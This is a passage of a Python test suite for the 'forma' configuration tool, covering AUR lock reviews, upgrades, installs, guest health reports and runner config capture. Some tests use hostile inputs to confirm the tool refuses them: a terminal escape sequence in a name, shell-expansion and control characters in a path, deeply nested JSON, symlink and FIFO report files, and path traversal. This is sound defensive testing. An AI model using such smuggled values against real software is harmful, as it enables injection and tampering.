    def test_gate_drops_the_record_of_an_undeclared_base(self):
        self.aur_setup({"foo": False})
        foo = self.entry("foo", self.aur_commit("foo", "1.0-1"), "1.0-1")
        bar = self.entry("bar", "b" * 40, "1.0-1")
        self.aur_rejected({"foo": foo, "bar": bar}, {"bar": "c" * 40})
        result = self.run_forma("upgrade", "aur")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": foo})
        self.assertIsNone(self.lock_records())
        # forma install only adds entries: the record stays with its entry.
        env = self.prepare_install()
        self.aur_setup({"foo": False, "baz": False})
        baz = self.aur_commit("baz", "2.0-1")
        self.aur_rejected({"foo": foo, "bar": bar}, {"bar": "c" * 40})
        result = self.run_forma("install", "--role", "minimal", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {"foo": foo, "bar": bar, "baz": self.entry("baz", baz, "2.0-1")},
        )
        self.assertEqual(self.lock_records(), {"bar": "c" * 40})

    def test_upgrade_system_keeps_a_rejected_head_without_a_warning(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_rejected({"foo": old}, {"foo": new["commit"]})
        (self.flake / "configuration.nix").write_text(
            '{\n  arch.snapshot = "2020-01-01";\n}\n'
        )
        result = self.run_forma("upgrade", "system", FORMA_ROOT=str(self.root))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"{new['commit'][:12]} rejected", result.stderr)
        self.assertNotIn("keep their locked commit", result.stderr)
        self.assertIn("deploy --update", self.recorded())
        self.assertEqual(self.aur_lock(), {"foo": old})

    def test_a_malformed_rejected_record_makes_the_lock_unreadable(self):
        self.aur_setup({"foo": False})
        foo = self.entry("foo", self.aur_commit("foo", "1.0-1"), "1.0-1")
        for rejected in (["foo"], {"foo": 1}, "foo"):
            with self.subTest(rejected=rejected):
                self.aur_rejected({"foo": foo}, rejected)
                result = self.run_forma("upgrade", "aur", "--yes")
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn("aur.lock is not a readable AUR lock", result.stderr)

    def test_gate_reject_needs_a_locked_base_and_a_new_commit(self):
        rule = "reject needs"
        with self.subTest("maintainer-only"):
            self.aur_setup({"foo": False})
            head = self.aur_commit("foo", "1.0-1")
            self.aur_rpc["foo"]["Maintainer"] = "bob"
            self.write_rpc()
            locked = {"foo": self.entry("foo", head, "1.0-1")}
            self.aur_lock(locked)
            status, output = self.run_forma_answering(["upgrade", "aur"], "r\ns\n")
            self.assertEqual(status, 0, output)
            self.assertEqual(output.count(QUESTION), 2, output)
            self.assertEqual(output.count(rule), 1, output)
            self.assertEqual(self.aur_lock(), locked)
            self.assertIsNone(self.lock_records())

        with self.subTest("moved-base"):
            self.aur_setup({"foo": False})
            self.aur_commit("newbase", "1.1-1", pkgnames=["foo"])
            locked = {"foo": self.entry("oldbase", "a" * 40, "1.0-1")}
            self.aur_lock(locked)
            status, output = self.run_forma_answering(["upgrade", "aur"], "r\ns\n")
            self.assertEqual(status, 0, output)
            self.assertEqual(output.count(QUESTION), 2, output)
            self.assertEqual(output.count(rule), 1, output)
            self.assertEqual(self.aur_lock(), locked)
            self.assertIsNone(self.lock_records())

        with self.subTest("first-entry"):
            self.aur_setup({"one": False, "two": False})
            old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
            self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
            locked = {"one": self.entry("pair", old, "1.0-1")}
            self.aur_lock(locked)
            status, output = self.run_forma_answering(["upgrade", "aur"], "r\ns\n")
            self.assertEqual(status, 0, output)
            self.assertEqual(output.count(QUESTION), 2, output)
            self.assertEqual(output.count(rule), 1, output)
            self.assertEqual(self.aur_lock(), locked)
            self.assertIsNone(self.lock_records())

    def test_a_rejection_outlasts_an_aur_problem(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        records = {"foo": new["commit"]}
        self.aur_rejected({"foo": old}, records)
        rpc = (self.aur / "rpc/v5/info").read_text()
        (self.aur / "rpc/v5/info").unlink()
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertEqual(self.lock_records(), records)
        (self.aur / "rpc/v5/info").write_text(
            json.dumps({"type": "multiinfo", "results": []})
        )
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("foo kept: the AUR has no such package", result.stderr)
        self.assertEqual(self.lock_records(), records)
        (self.aur / "rpc/v5/info").write_text(rpc)
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": old})
        self.assertEqual(self.lock_records(), records)

    def test_a_rejection_covers_a_later_pkgname_of_its_base(self):
        self.aur_setup({"one": False, "two": False})
        old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        head = self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        locked = {"one": self.entry("pair", old, "1.0-1")}
        self.aur_rejected(locked, {"pair": head})
        result = self.run_forma("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), locked)
        self.assertEqual(self.lock_records(), {"pair": head})
        named = [line for line in result.stderr.splitlines() if head[:12] in line]
        self.assertEqual(len(named), 1, result.stderr)
        for text in ("withdraw", '"rejected"'):
            self.assertIn(text, named[0])

        self.assertEqual(named[0].count("two"), 1, named[0])

    def snapshot_date(self):
        text = (self.flake / "configuration.nix").read_text()
        match = re.search(r'arch\.snapshot = "([^"]+)"', text)
        self.assertIsNotNone(match, text)
        assert match is not None

        return match.group(1)

    def test_upgrade_system_stops_when_the_review_stops(self):
        self.aur_setup({"alpha": False, "beta": False})
        alpha_old, alpha_new = self.aur_moved("alpha", "1.1-1")
        beta_old, _ = self.aur_moved("beta", "1.1-1")
        self.aur_lock({"alpha": alpha_old, "beta": beta_old})
        (self.flake / "configuration.nix").write_text(
            '{\n  arch.snapshot = "2020-01-01";\n}\n'
        )
        status, output = self.run_forma_answering(
            ["upgrade", "system"], "a\nq\n", FORMA_ROOT=str(self.root)
        )
        self.assertEqual(status, 130, output)
        self.assertEqual(self.aur_lock(), {"alpha": alpha_new, "beta": beta_old})
        self.assertEqual(self.snapshot_date(), "2020-01-01")
        self.assertFalse(any(" build " in call for call in self.recorded()))
        self.assertEqual(self.deploys(), [])

    def test_upgrade_system_warns_about_unreviewed_aur_changes(self):
        warning = "keep their locked commit while the repository packages upgrade"
        for case in ("no-terminal", "skip", "accept", "maintainer-only"):
            with self.subTest(case):
                name = f"pkg-{case}"
                self.aur_setup({name: False})
                self.calls.unlink(missing_ok=True)
                (self.flake / "configuration.nix").write_text(
                    '{\n  arch.snapshot = "2020-01-01";\n}\n'
                )
                if case == "maintainer-only":
                    head = self.aur_commit(name, "1.0-1")
                    old = self.entry(name, head, "1.0-1")
                    new = self.entry(name, head, "1.0-1", "bob")
                    self.aur_rpc[name]["Maintainer"] = "bob"
                    self.write_rpc()
                else:
                    old, new = self.aur_moved(name, "1.1-1")

                self.aur_lock({name: old})
                args = ["upgrade", "system"]
                env = {"FORMA_ROOT": str(self.root)}
                if case in ("no-terminal", "maintainer-only"):
                    result = self.run_forma(*args, **env)
                    status, output = result.returncode, result.stderr
                else:
                    answer = "s\n" if case == "skip" else "a\n"
                    status, output = self.run_forma_answering(args, answer, **env)
                    self.assertEqual(output.count(QUESTION), 1, output)

                self.assertEqual(status, 0, output)
                self.assertNotEqual(self.snapshot_date(), "2020-01-01")
                self.assertIn("deploy --update", self.recorded())
                warned = [line for line in output.splitlines() if warning in line]
                if case in ("no-terminal", "skip"):
                    self.assertEqual(self.aur_lock(), {name: old})
                    self.assertEqual(len(warned), 1, output)
                    self.assertIn(f"{name} ({old['commit'][:12]})", warned[0])
                else:
                    self.assertEqual(warned, [], output)

                if case == "accept":
                    self.assertEqual(self.aur_lock(), {name: new})

                if case == "maintainer-only":
                    self.assertEqual(self.aur_lock(), {name: old})
                    self.assertIn(f"1 change waits for a review: {name}", output)

    def test_install_without_yes_refuses_an_unlocked_aur_package(self):
        env = self.prepare_install()
        self.aur_setup({"foo": False})
        self.aur_commit("foo", "1.0-1")
        result = self.run_forma("install", "--role", "minimal", **env)
        self.assertEqual(result.returncode, 2, result.stderr)
        refusal = result.stderr.strip().splitlines()[-1]
        self.assertIn("foo", refusal)
        self.assertIn("--yes", refusal)
        self.assertEqual(self.deploys(), [])

    def test_install_reviews_the_first_aur_entries(self):
        env = self.prepare_install()
        values = "\n" * 5
        for case, count, answers, expected in (
            ("accept", 1, "a\nn\n", 0),
            ("skip", 2, "a\ns\n", 2),
            ("quit", 2, "a\nq\n", 130),
        ):
            with self.subTest(case):
                packages = [f"{case}-{n}" for n in range(1, count + 1)]
                self.aur_setup(dict.fromkeys(packages, False))
                heads = {name: self.aur_commit(name, "1.0-1") for name in packages}
                (self.flake / "aur.lock").unlink(missing_ok=True)
                self.calls.unlink(missing_ok=True)
                status, output = self.run_forma_answering(
                    ["install", "--role", "minimal", "--force"],
                    values + answers,
                    **env,
                )
                self.assertEqual(status, expected, output)
                self.assertEqual(output.count(QUESTION), count, output)
                first = packages[0]
                self.assertEqual(
                    self.aur_lock(), {first: self.entry(first, heads[first], "1.0-1")}
                )
                if case == "accept":
                    self.assertEqual(self.deploys(), ["deploy --plan"])
                    self.assertIn("Apply this plan", output)

                    continue

                self.assertEqual(self.deploys(), [])
                self.assertNotIn("Traceback", output)
                # Both stops name the unlocked package and the way on.
                message = output.strip().splitlines()[-1]
                for text in (packages[1], "forma upgrade aur", "upgrade system"):
                    self.assertIn(text, message)

    def test_upgrade_system_goes_on_with_the_lock_when_the_aur_does_not_answer(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        (self.aur / "rpc/v5/info").unlink()
        before = (self.flake / "aur.lock").read_bytes()
        status, output = self.run_forma_answering(
            ["upgrade", "system"], "", FORMA_ROOT=str(self.root)
        )
        self.assertEqual(status, 0, output)
        self.assertIn("warning: forma upgrade aur did not move every entry", output)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)
        self.assertIn("deploy --update", self.recorded())

    def test_upgrade_system_refuses_an_unlocked_package_before_any_change(self):
        self.aur_setup({"foo": False})
        configuration = self.flake / "configuration.nix"
        configuration.write_text('{\n  arch.snapshot = "2020-01-01";\n}\n')
        result = self.run_forma("upgrade", "system", FORMA_ROOT=str(self.root))
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("have no aur.lock entry: foo", result.stderr)
        self.assertIn('arch.snapshot = "2020-01-01";', configuration.read_text())
        self.assertFalse(any(" build " in call for call in self.recorded()))

    def test_iso_bootstrap_keeps_the_aur_lock(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1")
        before = (self.flake / "aur.lock").read_bytes()
        # A gate that runs would take the typed accept and move the lock.
        status, output = self.run_forma_answering(
            ["upgrade", "system"],
            "a\n",
            FORMA_ROOT=str(self.root),
            FORMA_KEEP_SNAPSHOT="1",
        )
        self.assertEqual(status, 0, output)
        self.assertNotIn(QUESTION, output)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)

    def test_iso_bootstrap_refuses_an_unlocked_package_before_any_build(self):
        self.aur_setup({"foo": False})
        result = self.run_forma(
            "upgrade", "system", FORMA_ROOT=str(self.root), FORMA_KEEP_SNAPSHOT="1"
        )
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("have no aur.lock entry: foo", result.stderr)
        self.assertFalse(any(" build " in call for call in self.recorded()))

    def test_install_locks_only_the_missing_aur_packages(self):
        env = self.prepare_install()
        self.aur_setup({"foo": False, "bar": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_commit("foo", "1.1-1")
        head = self.aur_commit("bar", "2.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        result = self.run_forma("install", "--role", "minimal", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {
                "foo": self.entry("foo", old, "1.0-1"),
                "bar": self.entry("bar", head, "2.0-1"),
            },
        )
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy --update"])

    def test_install_from_a_repository_keeps_its_lock(self):
        env = self.prepare_install()
        self.aur_setup({"foo": False})
        self.aur_commit("foo", "1.0-1")
        machine = self.root / "restored"
        result = self.run_forma(
            "--dir",
            str(machine),
            "install",
            "--repo",
            self.machine_repository(),
            "--yes",
            **env,
        )
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("have no aur.lock entry: foo", result.stderr)
        self.assertFalse((machine / "aur.lock").exists())
        self.assertEqual(self.deploys(), [])

    def aur_health(self):
        result = self.run_forma("checkhealth", FORMA_ROOT=str(self.root))
        return next(line for line in result.stdout.splitlines() if " aur " in line)

    def test_checkhealth_names_an_unlocked_aur_package(self):
        self.aur_setup({"foo": False}, installed={"foo": "1.0-1"})
        self.assertEqual(
            self.aur_health(),
            "warn  aur       no aur.lock entry for foo; run forma upgrade aur",
        )

    def test_checkhealth_names_an_aur_package_off_its_locked_version(self):
        self.aur_setup({"foo": False}, installed={"foo": "0.9-1"})
        self.aur_lock({"foo": self.entry("foo", "a" * 40, "1.0-1")})
        self.assertIn("foo 0.9-1 (locked 1.0-1)", self.aur_health())

    def test_checkhealth_accepts_a_held_aur_package_off_its_lock(self):
        self.aur_setup({"foo": True}, installed={"foo": "0.9-1"})
        self.aur_lock({"foo": self.entry("foo", "a" * 40, "1.0-1")})
        self.assertEqual(
            self.aur_health(), "ok    aur       AUR packages match aur.lock"
        )

    def guest_report(self, content):
        """Write the report of a WinBoat guest and return its checkhealth line."""
        report = self.home / ".local/state/nix-config/winboat/result.json"
        report.parent.mkdir(parents=True, exist_ok=True)
        report.write_text(content if isinstance(content, str) else json.dumps(content))

        return self.guest_health()

    def guest_health(self):
        # A report that holds the command, such as a FIFO, fails here.
        result = self.run_forma("checkhealth", timeout=10, FORMA_ROOT=str(self.root))
        lines = [line for line in result.stdout.splitlines() if " guest " in line]
        self.assertEqual(len(lines), 1, result.stderr)

        return lines[0]

    def declare_guest(self, apps, registry):
        """Install a fake WinBoat that declares these names."""
        package = self.root / "winboat"
        manifest = (
            package / "share/winboat/resources/guest_server/nix-config/manifest.json"
        )
        manifest.parent.mkdir(parents=True)
        manifest.write_text(
            json.dumps(
                {
                    "schemaVersion": 1,
                    "apps": [{"name": name} for name in apps],
                    "registry": [{"key": key, "name": name} for key, name in registry],
                }
            )
        )
        (package / "bin").mkdir()
        self.script(package / "bin/winboat", "exit 1")
        (self.root / "bin/winboat").symlink_to(package / "bin/winboat")

    @staticmethod
    def guest_app(name, status):
        return {
            "kind": "app",
            "name": name,
            "status": status,
            "reason": "hash-mismatch" if status == "failed" else None,
            "exitCode": None,
            "restartNeeded": False,
            "processesRemain": False,
            "cleanup": None,
        }

    @staticmethod
    def guest_value(name, status):
        return {
            "kind": "registry",
            "key": "HKCU\\Software\\Fixture",
            "name": name,
            "status": status,
            "reason": None,
        }

    @staticmethod
    def guest_result(*entries, **fields):
        return {
            "schemaVersion": 1,
            "manifest": "valid",
            "problems": [],
            "warnings": [],
            "entries": list(entries),
        } | fields

    def test_checkhealth_reports_what_failed_in_a_guest(self):
        key = "HKCU\\Software\\Fixture"
        failed = self.guest_result(self.guest_app("foo", "failed"))
        line = self.guest_report(failed)
        self.assertRegex(line, "^ok .* WinBoat is not installed")
        shutil.rmtree(self.home / ".local/state/nix-config/winboat")
        self.declare_guest(["foo", "bar"], [(key, "One"), (key, "")])
        self.assertTrue(self.guest_health().startswith("ok "))

        applied = self.guest_result(
            self.guest_app("foo", "installed"),
            self.guest_app("bar", "present"),
            self.guest_value("One", "applied"),
            self.guest_value("", "applied"),
        )
        self.guest_report(applied)
        report = self.home / ".local/state/nix-config/winboat/result.json"
        written = datetime.datetime(2026, 3, 4, 12).timestamp()
        os.utime(report, (written, written))
        self.assertRegex(self.guest_health(), "^ok .* 2026-03-04 names no problem")

        def changed(entry):
            """The complete result with this entry instead of the one of its name."""
            kept = [
                old
                for old in applied["entries"]
                if (old["kind"], old["name"]) != (entry["kind"], entry["name"])
            ]

            return applied | {"entries": [*kept, entry]}

        cases = {
            "app bar failed": changed(self.guest_app("bar", "failed")),
            f"registry value {key}\\One failed": changed(
                self.guest_value("One", "failed")
            ),
            f"registry value {key}\\(default) failed": changed(
                self.guest_value("", "failed")
            ),
            "undeclared app entries that failed: 1": changed(
                self.guest_app("evil\x1b[31m", "failed")
            ),
            "the guest refused its manifest": self.guest_result(
                manifest="invalid", problems=["evil"]
            ),
            "the guest did not set its clock": applied
            | {"warnings": ["time-sync-failed"]},
        }
        for problem, report in cases.items():
            with self.subTest(problem):
                line = self.guest_report(report)
                self.assertRegex(line, rf"^warn +guest +{re.escape(problem)}; read")
                self.assertNotIn("evil", line)
                self.assertNotIn("\x1b", line)

        # A declaration that is newer than the installation is no problem.
        note = f"registry value {key}\\(default) is declared after the installation"
        entries = applied["entries"][:-1]
        line = self.guest_report(applied | {"entries": entries})
        self.assertRegex(line, "^ok ")
        self.assertIn(note, line)

        entries = [*entries[:-1], self.guest_value("One", "failed")]
        line = self.guest_report(applied | {"entries": entries})
        self.assertRegex(line, "^warn ")
        self.assertIn(note, line)

    def test_checkhealth_refuses_an_unexpected_guest_report(self):
        self.declare_guest([], [])
        failed = self.guest_result(self.guest_app("evil", "failed"))
        entry = failed["entries"][0]
        reports = {
            "unknown key": failed | {"extra": 1},
            "unknown entry key": failed | {"entries": [entry | {"extra": 1}]},
            "wrong type": failed | {"entries": [entry | {"exitCode": "evil"}]},
            "unknown warning": failed | {"warnings": ["evil"]},
            "unknown status": failed | {"entries": [entry | {"status": "evil"}]},
            "too large": failed | {"problems": ["x" * 65536]},
            "no JSON": "evil",
            "deep JSON": "[" * 60000,
        }
        for name, content in reports.items():
            with self.subTest(name):
                self.assert_refused(self.guest_report(content))

        directory = self.home / ".local/state/nix-config/winboat"
        report = directory / "result.json"
        with self.subTest("directory that each account can write"):
            report.write_text(json.dumps(self.guest_result()))
            directory.chmod(0o777)
            line = self.guest_health()
            self.assert_refused(line)
            self.assertIn("run forma switch", line)
            directory.chmod(0o700)

        with self.subTest("symlink"):
            report.write_text(json.dumps(failed))
            report.rename(self.home / "elsewhere.json")
            report.symlink_to(self.home / "elsewhere.json")
            self.assert_refused(self.guest_health())

        with self.subTest("FIFO"):
            report.unlink()
            os.mkfifo(report)
            self.assert_refused(self.guest_health())

        with self.subTest("directory"):
            report.unlink()
            report.mkdir()
            self.assert_refused(self.guest_health())

        with self.subTest("symlink to the directory"):
            report.rmdir()
            (self.home / "elsewhere.json").rename(report)
            directory.rename(self.home / "elsewhere")
            directory.symlink_to(self.home / "elsewhere")
            self.assert_refused(self.guest_health())

    def test_checkhealth_reads_the_report_that_the_provisioner_writes(self):
        """The Windows scenario `share` of the provisioner compares its report
        with the same file."""
        key = "HKCU\\Software\\FormaFixture\\Share"
        self.declare_guest(["broken"], [(key, "Value")])
        line = self.guest_report(Path(INPUTS["guest"]).read_text())
        self.assertRegex(
            line, "^warn +guest +app broken failed; the guest did not set its clock; "
        )

    def assert_refused(self, line):
        self.assertTrue(line.startswith("warn "), line)
        self.assertIn("refused", line)
        self.assertNotIn("evil", line)

    def test_upgrade_self_offers_upgrade_system_for_missing_packages(self):
        self.upgrade_machine("github:abnertu/forma", "a" * 40)
        status, output = self.run_forma_answering(
            ["upgrade", "self"], "y\ny\n", SWITCH_STATUS="3"
        )
        self.assertEqual(status, 0, output)
        self.assertIn("Run forma upgrade system now?", output)
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy", "deploy --update"])

    def run_forma_answering(self, args, answers, **env):
        """Run forma on a terminal that has `answers` typed ahead."""
        master, slave = pty.openpty()
        os.write(master, answers.encode())
        process = subprocess.Popen(
            [FORMA, *args],
            env=(self.env | env),
            stdin=slave,
            stdout=slave,
            stderr=slave,
        )
        os.close(slave)

        return self.read_terminal(process, master)

    def run_forma_interrupting(self, args, answers, marker, count, **env):
        """Run forma on a terminal with `answers` typed ahead. Once the output
        holds `marker` `count` times, stop reading for a moment, so that forma
        blocks in a long write, then send SIGINT and read on."""
        master, slave = pty.openpty()
        process = subprocess.Popen(
            [FORMA, *args],
            env=(self.env | env),
            stdin=slave,
            stdout=slave,
            stderr=slave,
        )
        os.close(slave)
        os.write(master, answers.encode())
        output = bytearray()
        deadline = time.monotonic() + 10
        sent = False
        try:
            while True:
                if time.monotonic() > deadline:
                    raise TimeoutError(output.decode(errors="replace"))

                readable, _, _ = select.select([master], [], [], 0.2)
                if readable:
                    try:
                        chunk = os.read(master, 65536)
                    except OSError as error:
                        if error.errno != errno.EIO:
                            raise

                        break

                    if not chunk:
                        break

                    output.extend(chunk)

                if not sent and output.count(marker) >= count:
                    time.sleep(0.5)
                    process.send_signal(signal.SIGINT)
                    sent = True

            status = process.wait(timeout=10)
        finally:
            if process.poll() is None:
                process.kill()
                process.wait()

            os.close(master)

        self.assertTrue(sent, output.decode(errors="replace"))

        return status, output.decode().replace("\r\n", "\n")

    def runner_install(self):
        env = self.prepare_install()
        source = self.root / "public"
        source.mkdir()
        (source / "ca").mkdir()
        (source / "ca/public.crt").write_text("synthetic public certificate\n")
        (source / "lookup").mkdir()
        (source / "base.toml").write_text(
            '[gitlab]\nca_certificate = "ca/public.crt"\n'
        )
        (source / "frontend.toml").write_text('extends = "lookup/../base.toml"\n')
        controls = "".join(chr(value) for value in range(1, 32))
        nested = source / (
            'nested ${1+1} "quoted" \\ [ab]*? Unicode 台 control' + controls
        )
        nested.mkdir()
        (nested / "dotnet.toml").write_text('extends = "../base.toml"\n')
        # Unselected files must never enter the captured source or checkout.
        (source / "unselected.txt").write_text("synthetic excluded payload\n")
        selected = [source / "frontend.toml", nested / "dotnet.toml"]
        env |= {
            "FORMA_TEST_STORE": f"local?store={self.root}/store&state={self.root}/state&log={self.root}/log",
            "NIX_CONFIG": "experimental-features = nix-command flakes\n",
        }
        args = ["install", "--role", "runner"]
        for file in selected:
            args += ["--runner-config", str(file)]

        return source, selected, args, env

    def test_runner_install_captures_public_files_before_building(self):
        source, selected, args, env = self.runner_install()
        for machine in (self.root / "fresh", self.flake):
            with self.subTest(machine=machine):
                result = self.run_forma(
                    "--dir",
                    str(machine),
                    *args,
                    FORMA_TEST_TRACKED=str(machine),
                    **env,
                )
                self.assertEqual(result.returncode, 0, result.stderr)
                expected = [
                    Path("frontend.toml"),
                    selected[1].relative_to(source),
                    Path("base.toml"),
                    Path("ca/public.crt"),
                ]
                actual = sorted(
                    p.relative_to(machine / "runners")
                    for p in (machine / "runners").rglob("*")
                    if p.is_file()
                )
                self.assertEqual(
                    actual, sorted([*expected, Path("lookup/.nix-config-directory")])
                )
                self.assertTrue((machine / "runners/lookup").is_dir())
                for file in expected:
                    self.assertEqual(
                        (machine / "runners" / file).read_bytes(),
                        (source / file).read_bytes(),
                    )

                evaluated = subprocess.run(
                    [
                        NIX,
                        "--store",
                        env["FORMA_TEST_STORE"],
                        "eval",
                        "--impure",
                        "--json",
                        "--expr",
                        f'let source = builtins.fetchGit {{ url = "{machine}"; }}; in '
                        'builtins.map toString ((import (source + "/configuration.nix") {}).services.gitlabRunner.configFiles)',
                    ],
                    env=self.env | env,
                    text=True,
                    capture_output=True,
                )
                self.assertEqual(evaluated.returncode, 0, evaluated.stderr)
                snapshot_paths = json.loads(evaluated.stdout)
                snapshot = Path(snapshot_paths[0]).parent
                self.assertEqual(
                    [str(Path(p).relative_to(snapshot)) for p in snapshot_paths],
                    [str(file.relative_to(source)) for file in selected],
                )
                # A Git-filtered closure must still pass the real packaged capture helper.
                roundtrip_args = [
                    "--dir",
                    str(self.root / (machine.name + "-roundtrip")),
                    "install",
                    "--role",
                    "runner",
                ]
                for copied in snapshot_paths:
                    roundtrip_args += ["--runner-config", copied]

                roundtrip = self.run_forma(*roundtrip_args, **env)
                self.assertEqual(roundtrip.returncode, 0, roundtrip.stderr)
                for copied in snapshot_paths:
                    path = Path(copied)
                    base = path.parent / tomllib.loads(path.read_text())["extends"]
                    certificate = (
                        base.parent
                        / tomllib.loads(base.read_text())["gitlab"]["ca_certificate"]
                    )
                    self.assertEqual(
                        certificate.read_text(), "synthetic public certificate\n"
                    )

                self.assertEqual(
                    [c for c in self.recorded() if c.startswith("deploy")],
                    ["deploy --plan", "deploy --plan"],
                )
                self.calls.unlink()

    def test_runner_install_rejects_invalid_sources_before_writing(self):
        source, _, args, env = self.runner_install()
        original = (self.flake / "configuration.nix").read_bytes()
        file = source / "frontend.toml"
        outside = self.root / "outside.toml"
        outside.write_text("# synthetic outside source\n")
        (source / "link.toml").symlink_to(outside)
        for contents in (
            "[invalid TOML",
            'extends = "missing.toml"',
            'extends = "../outside.toml"',
            'extends = "link.toml"',
        ):
            with self.subTest(contents=contents):
                file.write_text(contents)
                result = self.run_forma(*args, "--yes", **env)
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertEqual(
                    (self.flake / "configuration.nix").read_bytes(), original
                )
                self.assertFalse((self.flake / "runners").exists())
                self.assertFalse(
                    any(
                        c.startswith("deploy") or " build " in c
                        for c in self.recorded()
                    )
                )

    def test_runner_install_stages_only_literal_public_paths(self):
        source, _, args, env = self.runner_install()
        selected = source / "glob*/dotnet.toml"
        selected.parent.mkdir()
        selected.write_text('extends = "../base.toml"\n')
        args[-1] = str(selected)
        unrelated = self.flake / "runners/glob-foreign/dotnet.toml"
        unrelated.parent.mkdir(parents=True)
        unrelated.write_text("# unrelated synthetic policy\n")
        result = self.run_forma(*args, **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        tracked = subprocess.run(
            [
                "git",
                "-C",
                str(self.flake),
                "ls-files",
                "--error-unmatch",
                "--",
                "runners/glob-foreign/dotnet.toml",
            ],
            capture_output=True,
        )
        self.assertNotEqual(tracked.returncode, 0)
        self.assertEqual(unrelated.read_text(), "# unrelated synthetic policy\n")

    def test_runner_install_preserves_identical_files_and_rejects_conflicts(self):
        source, _, args, env = self.runner_install()
        destination = self.flake / "runners"
        destination.mkdir()
        target = destination / "frontend.toml"
        target.write_bytes((source / "frontend.toml").read_bytes())
        os.utime(target, ns=(123456789, 123456789))
        before = target.stat()
        result = self.run_forma(*args, **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            (target.stat().st_ino, target.stat().st_mtime_ns),
            (before.st_ino, before.st_mtime_ns),
        )
        original = (self.flake / "configuration.nix").read_bytes()
        for target in (
            destination / "frontend.toml",
            destination / "lookup/.nix-config-directory",
        ):
            saved = target.read_bytes()
            for conflict in ("different content", "symlink"):
                with self.subTest(target=target.name, conflict=conflict):
                    target.unlink()
                    if conflict == "symlink":
                        target.symlink_to(source / "frontend.toml")
                    else:
                        target.write_text(conflict)

                    self.calls.unlink(missing_ok=True)
                    result = self.run_forma(*args, "--force", "--yes", **env)
                    self.assertEqual(result.returncode, 2, result.stderr)
                    self.assertIn("Runner destination", result.stderr)
                    self.assertEqual(
                        (self.flake / "configuration.nix").read_bytes(), original
                    )
                    self.assertFalse(
                        any(
                            c.startswith("deploy") or " build " in c
                            for c in self.recorded()
                        )
                    )

            target.unlink()
            target.write_bytes(saved)

    def test_install_refuses_before_writing(self):
        cases = (
            ({}, ("--user", "bob")),
            ({}, ("--hostname", "Bad.Name")),
            # useradd and hostnamectl accept at most 32 characters.
            ({}, ("--hostname", "h" * 33)),
            ({}, ("--snapshot", "2026-13-01")),
            ({"wheel": "someone"}, ()),
            ({}, ("--role", "runner")),
            ({}, ("--runner-config", "/synthetic/frontend.toml")),
        )
        for setup, args in cases:
            with self.subTest(args=args, setup=setup):
                self.tearDown_install()
                env = self.prepare_install(**setup)
                result = self.run_forma("install", "--yes", *args, **env)
                self.assertEqual(result.returncode, 2)
                self.assertEqual(
                    (self.flake / "configuration.nix").read_text(),
                    "# shipped example\n",
                )
                self.assertEqual(self.recorded(), [])

    FALLBACK = "is not a supported UTF-8 locale"

    def install_locale(self, *args, **env):
        """Install into a fresh fixture; the result and the written `lang`."""
        self.tearDown_install()
        result = self.run_forma(
            "install", "--yes", *args, **(self.prepare_install() | env)
        )
        written = (self.flake / "configuration.nix").read_text()
        lang = re.search(r'lang = "([^"]*)";', written)

        return result, lang[1] if lang else None

    def test_install_maps_lang_to_a_supported_locale(self):
        for lang, expected in (
            ("ur_PK.UTF-8", "ur_PK"),
            ("sr_RS.utf8@latin", "sr_RS@latin"),
            ("en_US.utf8", "en_US.UTF-8"),
            # glibc compares the codeset without case and dashes.
            ("en_US.UTF8", "en_US.UTF-8"),
            ("en_US.utf-8", "en_US.UTF-8"),
        ):
            with self.subTest(lang=lang):
                result, written = self.install_locale(LANG=lang)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(written, expected)
                self.assertNotIn(self.FALLBACK, result.stdout + result.stderr)

    def test_install_falls_back_from_an_unsupported_lang_with_one_line(self):
        for lang in ("C", "en_US", "es_419.UTF-8"):
            with self.subTest(lang=lang):
                result, written = self.install_locale(LANG=lang)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(written, "en_US.UTF-8")
                line = (
                    f"LANG={lang} is not a supported UTF-8 locale; "
                    "the locale is en_US.UTF-8"
                )
                self.assertEqual(result.stderr.splitlines().count(line), 1)
                self.assertNotIn(self.FALLBACK, result.stdout)

        result, written = self.install_locale("--locale", "sr_RS@latin", LANG="C")
        self.assertEqual(result.returncode, 0, result.stderr)
